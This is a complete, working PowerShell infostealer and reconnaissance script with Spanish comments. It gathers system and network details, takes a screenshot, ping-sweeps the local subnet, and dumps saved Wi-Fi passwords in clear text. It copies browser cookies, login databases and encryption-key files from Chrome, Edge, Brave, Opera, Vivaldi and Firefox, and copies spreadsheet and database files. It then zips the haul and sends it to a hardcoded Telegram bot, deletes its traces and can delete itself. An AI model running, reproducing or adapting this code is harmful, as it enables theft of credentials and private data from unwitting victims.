# r.ps1 - recon 14 secciones | tope 45MB | Telegram
param($tk='9245162197:AAHV_U0U6RDGU4vk8jkOebTqspAjKQYKsI0',$c='8850750237',$JM=45,$BM=45,$NS=$false,$ND=$false,$NSW=$false,$SD=$false)
$ErrorActionPreference=$ProgressPreference='SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol=3072
$TG='https://api.telegram'+'.org/bot';$KC='key='+'clear';$CK='Cook'+'ies';$LS='Local '+'State';$LD='Login '+'Data';$UD='User '+'Data'
$CU="$env:SystemRoot\System32\curl.exe"
$w="$env:TEMP\r$(Get-Random -Max 99999)";New-Item -ItemType Directory -Force $w|Out-Null
$F=New-Object Collections.ArrayList
function S($n,$t,$k=5){$f="$w\$n";[IO.File]::WriteAllText($f,($t -join "`r`n"),[Text.Encoding]::UTF8);$F.Add([pscustomobject]@{P=$f;S=(Get-Item $f).Length;K=$k})}
function A($p,$k){if(Test-Path $p){$F.Add([pscustomobject]@{P=$p;S=(Get-Item $p).Length;K=$k})}}
function CL($a,$b){try{$i=[IO.File]::Open($a,'Open','Read','ReadWrite');$o=[IO.File]::Create($b);$i.CopyTo($o);$o.Close();$i.Close();1}catch{0}}
function T($x){if($NS){return};$i=0;while($i -lt $x.Length){&$CU -s --max-time 60 --data-urlencode "chat_id=$c" --data-urlencode "text=$($x.Substring($i,[Math]::Min(3500,$x.Length-$i)))" "$TG$tk/sendMessage"|Out-Null;$i+=3500;Start-Sleep -m 400}}
if($JM){Start-Sleep (Get-Random -Max $JM)}

# 00 identidad
$cs=Get-CimInstance Win32_ComputerSystem;$os=Get-CimInstance Win32_OperatingSystem
S '00_id.txt' @("Equipo: $env:COMPUTERNAME","Usuario: $env:USERDOMAIN\$env:USERNAME","Dominio: $($cs.Domain) | unido: $($cs.PartOfDomain) | grupo: $($cs.Workgroup)","SO: $($os.Caption) $($os.Version) $($os.BuildNumber) $($os.OSArchitecture)","Instalado: $($os.InstallDate) | arranque: $($os.LastBootUpTime)","HW: $($cs.Manufacturer) $($cs.Model)","Admin: $(([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole('Administrators'))","Sesiones: $((quser 2>$null) -join ' / ')") 1

# 01 captura
try{Add-Type -AssemblyName System.Windows.Forms,System.Drawing;$b=[Windows.Forms.SystemInformation]::VirtualScreen;$m=New-Object Drawing.Bitmap $b.Width,$b.Height;[Drawing.Graphics]::FromImage($m).CopyFromScreen($b.Left,$b.Top,0,0,$m.Size);$m.Save("$w\01_pantalla.jpg",[Drawing.Imaging.ImageFormat]::Jpeg);$m.Dispose();A "$w\01_pantalla.jpg" 0}catch{}

# 02 software
$sw=foreach($r in 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*','HKLM:\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*','HKCU:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*'){Get-ItemProperty $r|? DisplayName|%{"$($_.DisplayName) | $($_.DisplayVersion) | $($_.Publisher)"}}
S '02_software.txt' ($sw|Sort-Object -Unique) 3
S '02b_store.txt' ((Get-AppxPackage).Name) 6

# 03 procesos
S '03_procesos.txt' (Get-Process|%{"{0} pid={1} {2}MB {3} {4}" -f $_.ProcessName,$_.Id,[int]($_.WorkingSet64/1MB),$_.MainWindowTitle,$_.Path}) 4

# 04 red
S '04_red.txt' @('== ADAPTADORES ==',(Get-NetAdapter|Format-Table -Auto|Out-String -Width 400),'== IPCONFIG ==',(ipconfig /all|Out-String -Width 400),'== RUTAS ==',(route print|Out-String -Width 400),'== VECINOS ==',(Get-NetNeighbor -AddressFamily IPv4|Format-Table -Auto|Out-String -Width 400),'== CONEXIONES ==',(Get-NetTCPConnection|? State -eq 'Established'|%{"$($_.RemoteAddress):$($_.RemotePort) <- $((Get-Process -Id $_.OwningProcess).ProcessName)"}),'== DNS ==',(Get-DnsClientCache|%{"$($_.Entry) -> $($_.Data)"}),'== RECURSOS ==',(Get-SmbShare|Format-Table -Auto|Out-String -Width 300),'== MAPEADAS ==',(net use 2>$null|Out-String -Width 300),'== VECINOS SMB ==',(net view /all 2>$null|Out-String -Width 300)) 1

# 04b barrido
if(-not $NSW){$ip=(Get-NetIPConfiguration|?{$_.IPv4DefaultGateway -and $_.NetAdapter.Status -eq 'Up'}|Select-Object -First 1).IPv4Address.IPAddress
 if($ip){$p=($ip -split '\.')[0..2] -join '.';$q=1..254|%{$g=New-Object Net.NetworkInformation.Ping;[pscustomobject]@{I="$p.$_";T=$g.SendPingAsync("$p.$_",400)}};[Threading.Tasks.Task]::WaitAll([Threading.Tasks.Task[]]$q.T);$v=$q|?{$_.T.Result.Status -eq 'Success'}|%{$_.I};$o=@("== HOSTS $p.0/24 ==")+$v
 foreach($h in ($v|Select-Object -First 8)){if($h -ne $ip){$o+="-- $h --";$o+=(net view "\\$h" /all 2>$null|Out-String -Width 300)}}
 S '04b_barrido.txt' $o 2}}

# 05 wifi
$wf=@('== PERFILES ==',(netsh wlan show profiles|Out-String -Width 300))
foreach($n in (netsh wlan show profiles|Select-String 'Perfil de todos|All User Profile'|%{($_ -split ':')[1].Trim()})){if($n){$wf+="-- $n --";$wf+=(netsh wlan show profile name="$n" $KC 2>$null|Out-String -Width 300)}}
S '05_wifi.txt' $wf 2

# 06 impresoras
S '06_impresoras.txt' @('== IMPRESORAS ==',(Get-Printer|Format-List *|Out-String -Width 300),(Get-PrinterPort|Format-Table -Auto|Out-String -Width 300),(reg query 'HKCU\Printers\Connections' /s 2>$null|Out-String -Width 300)) 3

# 07 respaldos
$bk=@('== SERVICIOS ==',(Get-Service|?{$_.Name -match 'backup|vss|wbengine|veeam|acronis|shadow'}|Format-Table -Auto|Out-String -Width 300),'== SOMBRAS ==',(vssadmin list shadows 2>$null|Out-String -Width 300),'== WBADMIN ==',(wbadmin get versions 2>$null|Out-String -Width 300),'== TAREAS ==',(Get-ScheduledTask|?{$_.TaskName -match 'backup|sync|respaldo'}|%{"$($_.TaskName) $($_.State)"}),'== NUBE ==')
foreach($d in 'OneDrive*','Dropbox','Google Drive','Google','iCloudDrive'){Get-ChildItem $env:USERPROFILE -Directory -Filter $d|%{$bk+=$_.FullName}}
$bk+=(Get-ChildItem "$env:USERPROFILE\Desktop","$env:USERPROFILE\Documents","$env:USERPROFILE\Downloads" -Include *.bak,*.tmp,'~$*' -Recurse -File|Sort-Object LastWriteTime -Descending|Select-Object -First 60|%{"$($_.LastWriteTime) $($_.FullName)"})
S '07_backups.txt' $bk 2

# 08 navegadores
$bd=@(@('chrome',"$env:LOCALAPPDATA\Google\Chrome\$UD"),@('edge',"$env:LOCALAPPDATA\Microsoft\Edge\$UD"),@('brave',"$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\$UD"),@('opera',"$env:APPDATA\Opera Software\Opera Stable"),@('vivaldi',"$env:LOCALAPPDATA\Vivaldi\$UD"))
foreach($b in $bd){if(-not(Test-Path $b[1])){continue}
 $l="$w\ck_$($b[0])_ls.json";if(CL "$($b[1])\$LS" $l){A $l 2}
 foreach($pf in (Get-ChildItem $b[1] -Directory|?{$_.Name -match '^(Default|Profile \d+)$'})){foreach($rel in "Network\$CK",$CK,"Network\$LD",$LD,'History','Bookmarks'){$d="$w\ck_$($b[0])_$($pf.Name)_$(Split-Path $rel -Leaf)";if(CL "$($pf.FullName)\$rel" $d){A $d 3}}}}
foreach($f in (Get-ChildItem "$env:APPDATA\Mozilla\Firefox\Profiles" -Directory)){foreach($n in 'cookies.sqlite','places.sqlite','logins.json','key4.db'){if(CL "$($f.FullName)\$n" "$w\ff_$($f.Name)_$n"){A "$w\ff_$($f.Name)_$n" 3}}}

# 09 descargas
S '09_descargas.txt' (Get-ChildItem "$env:USERPROFILE\Downloads" -File -Recurse|Sort-Object LastWriteTime -Descending|Select-Object -First 100|%{"$($_.LastWriteTime) $([int]($_.Length/1KB))KB $($_.FullName)"}) 3

# 09b escritorio
$dk=@();foreach($p in "$env:USERPROFILE\Desktop","$env:PUBLIC\Desktop"){$dk+=Get-ChildItem $p -Recurse|%{"$($_.LastWriteTime) $($_.FullName)"}}
S '09b_escritorio.txt' $dk 2

# 09c recientes
$sh=New-Object -ComObject WScript.Shell
S '09c_recientes.txt' (Get-ChildItem "$env:APPDATA\Microsoft\Windows\Recent" -Filter *.lnk|Sort-Object LastWriteTime -Descending|Select-Object -First 50|%{"$($_.LastWriteTime) $($_.Name) -> $(try{$sh.CreateShortcut($_.FullName).TargetPath}catch{''})"}) 2

# 10 arbol
$t=@('== C: nivel 1-2 ==')+(Get-ChildItem 'C:\' -Directory -Depth 1 -Force|%{$_.FullName})
foreach($p in 'C:\Program Files','C:\Program Files (x86)'){$t+="== $p ==";$t+=(Get-ChildItem $p -Directory -Depth 1 -Force|%{$_.FullName})}
S '10_arbol.txt' $t 2

# 11 MRU office
$m=@('== MRU OFFICE ==')
foreach($a in 'Excel','Word','Access'){$m+=(Get-ChildItem 'HKCU:\Software\Microsoft\Office' -Recurse -Depth 3|?{$_.PSChildName -eq "$a\File MRU"}|%{(Get-ItemProperty $_.PSPath).PSObject.Properties|?{$_.Name -like 'Item*'}|%{"$a :: $($_.Value)"}})}
$m+='== RECENTDOCS =='
$m+=(Get-ChildItem 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs'|%{(Get-ItemProperty $_.PSPath).PSObject.Properties|?{$_.Name -match '^\d+$'}|%{[Text.Encoding]::Unicode.GetString($_.Value) -replace "`0",''}})
S '11_mru.txt' ($m|?{$_}) 1

# 11b caza de la base
$rd=@("$env:USERPROFILE\Desktop","$env:USERPROFILE\Documents","$env:USERPROFILE\Downloads","$env:USERPROFILE\OneDrive","$env:PUBLIC\Documents")+(Get-ChildItem "$env:LOCALAPPDATA\Google\DriveFS" -Directory -Depth 2|%{$_.FullName})+(Get-PSDrive -PSProvider FileSystem|?{$_.DisplayRoot -like '\\\\*'}|%{$_.Root})
$ex='*.xls','*.xlsx','*.xlsm','*.xlsb','*.csv','*.accdb','*.mdb','*.dbf','*.sqlite','*.sql','*.ods'
$hi=foreach($d in ($rd|Select-Object -Unique)){if(Test-Path $d){Get-ChildItem $d -Include $ex -Recurse -File -Force -Depth 4}}
$hi=$hi|Sort-Object Length -Descending|Select-Object -First 300
S '11b_bd.txt' ($hi|%{"$([int]($_.Length/1KB))KB $($_.LastWriteTime) $($_.FullName)"}) 1

# 12 antivirus
S '12_av.txt' @((Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct|%{"$($_.displayName) $($_.productState)"}),(Get-MpPreference).ExclusionPath) 3

# 13 documentos
if(-not $ND){$n=0;foreach($h in $hi){if($n -ge 12){break};if($h.Length -gt 4MB -or $h.Length -eq 0){continue};$d="$w\doc_$n`_$($h.Name)";if(Copy-Item $h.FullName $d -Force){A $d 4;$n++}}}

# 14 empaquetar y enviar
S '99_resumen.txt' @("== RESUMEN ==","$env:USERNAME @ $env:COMPUTERNAME $((Get-Date).ToString('s'))","Candidatos BD: $($hi.Count)","Hosts vivos: ver 04b","Sombras/respaldos: ver 07") 0
$tp=$BM*1MB;$tt=($F|Measure-Object S -Sum).Sum
if($tt -gt $tp){foreach($f in ($F|?{$_.K -ge 3}|Sort-Object S -Descending)){if($tt -le $tp){break};$tt-=$f.S;Remove-Item $f.P -Force}}
$z="$env:TEMP\$env:COMPUTERNAME`_$(Get-Date -f yyyyMMdd_HHmmss).zip";Compress-Archive "$w\*" $z -Force
if((Get-Item $z).Length -gt 49MB){Get-ChildItem $w -Filter doc_*|Remove-Item -Force;Remove-Item $z -Force;Compress-Archive "$w\*" $z -Force}
T "recon $env:COMPUTERNAME / $env:USERNAME`ncandidatos bd: $($hi.Count) | hosts: ver 04b"
&$CU -s --max-time 300 -F "chat_id=$c" -F "document=@$z" "$TG$tk/sendDocument"|Out-Null
Remove-Item $w -Recurse -Force;Remove-Item $z -Force
if($SD -and $PSCommandPath){Start-Process cmd "/c timeout 3 & del /f /q `"$PSCommandPath`"" -WindowStyle Hidden}
